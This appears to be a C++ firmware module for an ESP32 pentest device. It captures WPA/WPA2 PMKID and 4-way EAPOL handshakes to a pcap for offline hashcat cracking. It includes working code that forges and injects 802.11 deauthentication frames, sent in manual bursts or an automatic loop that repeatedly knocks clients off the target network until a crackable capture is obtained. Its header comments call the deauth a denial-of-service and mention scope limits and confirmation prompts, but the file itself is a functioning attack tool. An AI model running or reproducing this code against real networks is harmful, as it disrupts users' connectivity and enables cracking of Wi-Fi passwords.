// =============================================================================
//  handshake.cpp - WPA/WPA2 audit capture (PMKID + 4-way EAPOL) -> .pcap
//
//  Passive path (always allowed): sit on the target AP's channel in monitor
//  mode and write any EAPOL frames + the beacon to a pcap you can crack offline
//  with hashcat (-m 22000).
//
//  Active path (gated by gFlags.allowActive + per-run confirm): send a short
//  burst of deauth frames to nudge an associated client into re-handshaking so
//  the 4-way is captured faster.
//
//  *** RoE NOTE ***  Deauthentication is a denial-of-service. It knocks the
//  targeted client(s) off the AP for the duration of the burst and can affect
//  OTHER clients on that BSSID. Only fire it against devices inside your signed
//  scope, and account for the disruption window in your rules of engagement.
//  Raw deauth TX also depends on the ESP-IDF build permitting injected mgmt
//  frames (see README: "Deauth / raw frame injection").
// =============================================================================
#include "modules.h"
#include "../ui.h"
#include "../sdlog.h"
#include "../config.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include "../gps.h"
#include "../rtcclock.h"
#include "../session.h"

namespace mod {

static portMUX_TYPE h_mux = portMUX_INITIALIZER_UNLOCKED;
static volatile uint32_t s_eapol = 0, s_pmkid = 0, s_beacons = 0;
static volatile bool s_apEapol = false;   // EAPOL from AP (M1/M3) seen
static volatile bool s_staEapol = false;  // EAPOL from STA (M2/M4) seen

// frames to flush to pcap (filled in cb, drained in loop)
struct Frame { uint16_t len; uint8_t data[512]; };
static const int kQ = 8;
static Frame s_q[kQ];
static volatile int s_qh = 0, s_qt = 0;

static uint8_t s_targetBssid[6];
static bool    s_haveTarget = false;

static void IRAM_ATTR hsniff(void* buf, wifi_promiscuous_pkt_type_t type) {
  auto* p = reinterpret_cast<wifi_promiscuous_pkt_t*>(buf);
  const uint8_t* pl = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 24) return;

  uint8_t ftype   = (pl[0] >> 2) & 0x03;
  uint8_t subtype = (pl[0] >> 4) & 0x0F;

  // Only keep frames for the chosen BSSID (addr3) to keep the pcap clean.
  const uint8_t* a3 = pl + 16;
  if (s_haveTarget && memcmp(a3, s_targetBssid, 6) != 0) return;

  bool keep = false;
  if (ftype == 0 && subtype == 8) {           // beacon (for essid/pcap context)
    portENTER_CRITICAL_ISR(&h_mux); s_beacons++; portEXIT_CRITICAL_ISR(&h_mux);
    keep = true;
  } else if (ftype == 2) {                     // data: look for EAPOL (0x888E)
    for (int i = 24; i + 1 < len && i < 64; ++i) {
      if (pl[i] == 0x88 && pl[i + 1] == 0x8E) {
        bool fromDS = pl[1] & 0x02;   // AP -> STA (M1/M3)
        bool toDS   = pl[1] & 0x01;   // STA -> AP (M2/M4)
        portENTER_CRITICAL_ISR(&h_mux);
        s_eapol++;
        if (fromDS) s_apEapol = true;
        if (toDS)   s_staEapol = true;
        portEXIT_CRITICAL_ISR(&h_mux);
        // crude PMKID presence check: RSN PMKID KDE tag in key data
        for (int j = i; j + 3 < len; ++j)
          if (pl[j]==0x00 && pl[j+1]==0x0F && pl[j+2]==0xAC && pl[j+3]==0x04) {
            portENTER_CRITICAL_ISR(&h_mux); s_pmkid++; portEXIT_CRITICAL_ISR(&h_mux);
            break;
          }
        keep = true;
        break;
      }
    }
  }
  if (!keep) return;

  int next = (s_qh + 1) % kQ;
  if (next != s_qt) {
    int n = len > 512 ? 512 : len;
    s_q[s_qh].len = n;
    memcpy(s_q[s_qh].data, pl, n);
    s_qh = next;
  }
}

static bool popFrame(Frame& out) {
  bool ok = false;
  portENTER_CRITICAL(&h_mux);
  if (s_qt != s_qh) { out = s_q[s_qt]; s_qt = (s_qt + 1) % kQ; ok = true; }
  portEXIT_CRITICAL(&h_mux);
  return ok;
}

// ---- deauth frame (addr1=client/broadcast, addr2=addr3=BSSID) --------------
static uint8_t s_deauth[26] = {
  0xC0, 0x00, 0x00, 0x00,              // type/subtype=deauth, duration
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,        // addr1 (dest) - filled per target
  0,0,0,0,0,0,                         // addr2 (BSSID) - filled
  0,0,0,0,0,0,                         // addr3 (BSSID) - filled
  0x00, 0x00,                          // seq
  0x07, 0x00                           // reason: class-3 frame from nonassoc
};

static void sendDeauthBurst(const uint8_t* bssid, const uint8_t* client, int n) {
  memcpy(s_deauth + 4,  client, 6);   // addr1
  memcpy(s_deauth + 10, bssid,  6);   // addr2
  memcpy(s_deauth + 16, bssid,  6);   // addr3
  for (int i = 0; i < n; ++i) {
    // esp_wifi_80211_tx: requires IDF that allows injected mgmt frames.
    esp_wifi_80211_tx(WIFI_IF_STA, s_deauth, sizeof(s_deauth), false);
    delay(2);
  }
}

static String macStr(const uint8_t* m) {
  char b[18];
  snprintf(b, sizeof(b), "%02X:%02X:%02X:%02X:%02X:%02X", m[0],m[1],m[2],m[3],m[4],m[5]);
  return String(b);
}

void handshakeCapture() {
  uint8_t ch; String essid;

  // Use the shared target from Scan if one is set and the operator accepts it;
  // otherwise pick via a fresh passive scan.
  if (gTarget.set && ui::confirm("Use target?",
                                 gTarget.ssid[0] ? gTarget.ssid : "<hidden>",
                                 "set from WiFi Scan")) {
    memcpy(s_targetBssid, gTarget.bssid, 6);
    s_haveTarget = true;
    ch = gTarget.channel;
    essid = String(gTarget.ssid);
  } else {
    ui::header("HS: select target");
    WiFi.mode(WIFI_STA); WiFi.disconnect(true, true); delay(80);
    int n = WiFi.scanNetworks(false, true);
    if (n <= 0) { ui::toast("No APs", 1000); return; }
    std::vector<String> items; items.reserve(n);
    for (int i = 0; i < n; ++i)
      items.push_back(String(WiFi.RSSI(i)) + " c" + WiFi.channel(i) + " " +
                      (WiFi.SSID(i).length()? WiFi.SSID(i) : String("<hidden>")));
    int sel = ui::menu("Target AP", items);
    if (sel < 0) { WiFi.scanDelete(); return; }
    memcpy(s_targetBssid, WiFi.BSSID(sel), 6);
    s_haveTarget = true;
    ch = WiFi.channel(sel);
    essid = WiFi.SSID(sel);
    WiFi.scanDelete();
  }

  // 2) start capture on the target channel
  s_eapol = s_pmkid = s_beacons = 0; s_qh = s_qt = 0;
  s_apEapol = s_staEapol = false;
  gps::begin(); gps::update();
  esp_wifi_set_promiscuous(false);
  wifi_promiscuous_filter_t filt = {
    .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA };
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&hsniff);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

  String path = sdlog::uniquePath("handshake", "pcap");
  sdlog::pcapOpen(path);
  String metaPath = path; metaPath.replace(".pcap", ".txt");
  sdlog::appendLine(metaPath, "essid=" + essid);
  sdlog::appendLine(metaPath, "bssid=" + macStr(s_targetBssid));
  sdlog::appendLine(metaPath, "channel=" + String(ch));
  sdlog::appendLine(metaPath, "started=" + clk::stamp());
  sdlog::appendLine(metaPath, "gps=" + gps::csv());

  ui::LogPane pane("HS capture");
  pane.push("ESSID " + essid);
  pane.push("BSSID " + macStr(s_targetBssid));
  pane.push("ch " + String(ch) + "  -> " + path);
  pane.push(gFlags.allowActive ? "d=deauth  a=auto-chain" : "passive (active OFF)");

  // Auto-chain: periodically deauth until a crackable capture appears, then stop.
  bool autoChain = false;
  if (gFlags.allowActive && ui::confirm("Auto-chain?", "deauth until captured",
                                        "repeated DoS bursts")) {
    autoChain = true;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  }
  uint8_t bcastA[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};

  uint32_t lastStat = 0, lastAuto = 0;
  for (;;) {
    char k = ui::readKey();
    if (k == KEY_BACK) break;

    bool captured = s_pmkid || (s_apEapol && s_staEapol);
    if (autoChain && !captured && gFlags.allowActive && millis() - lastAuto > 3000) {
      sendDeauthBurst(s_targetBssid, bcastA, 12);
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      pane.push("auto-deauth x12");
      lastAuto = millis();
    } else if (autoChain && captured) {
      autoChain = false;
      pane.push("** captured - auto stop **");
    }

    // manual nudge
    if (k == 'a' && gFlags.allowActive) { autoChain = !autoChain; pane.push(autoChain ? "auto ON" : "auto OFF"); }
    if (k == 'd') {
      if (!gFlags.allowActive) { pane.push("blocked: enable Active"); }
      else if (ui::confirm("Deauth burst",
                           "DoS: kicks clients off",
                           essid.c_str())) {
        uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        sendDeauthBurst(s_targetBssid, bcast, 16);
        pane.push("sent 16 deauth");
        // re-arm display/channel after the confirm screen
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      }
    }

    Frame f;
    while (popFrame(f)) sdlog::pcapWrite(f.data, f.len);

    if (millis() - lastStat > 400) {
      const char* v = s_pmkid ? "PMKID!" :
                      (s_apEapol && s_staEapol ? "4WAY!" : (s_eapol ? "partial" : "..."));
      pane.status(String(v) + " e:" + s_eapol + " p:" + s_pmkid +
                  " b:" + s_beacons + "  `=back");
      lastStat = millis();
    }
    delay(3);
  }

  esp_wifi_set_promiscuous(false);
  sdlog::pcapClose();
  const char* verdict = s_pmkid ? "PMKID-crackable" :
                        (s_apEapol && s_staEapol ? "4way-likely-crackable" :
                         (s_eapol ? "partial-not-crackable" : "no-eapol"));
  sdlog::appendLine(metaPath, String("ended=") + clk::stamp());
  sdlog::appendLine(metaPath, String("eapol=") + s_eapol + " pmkid=" + s_pmkid);
  sdlog::appendLine(metaPath, String("verdict=") + verdict);
  session::bump("handshakes");
  s_haveTarget = false;
  ui::toast(verdict, 1200);
}

}  // namespace mod
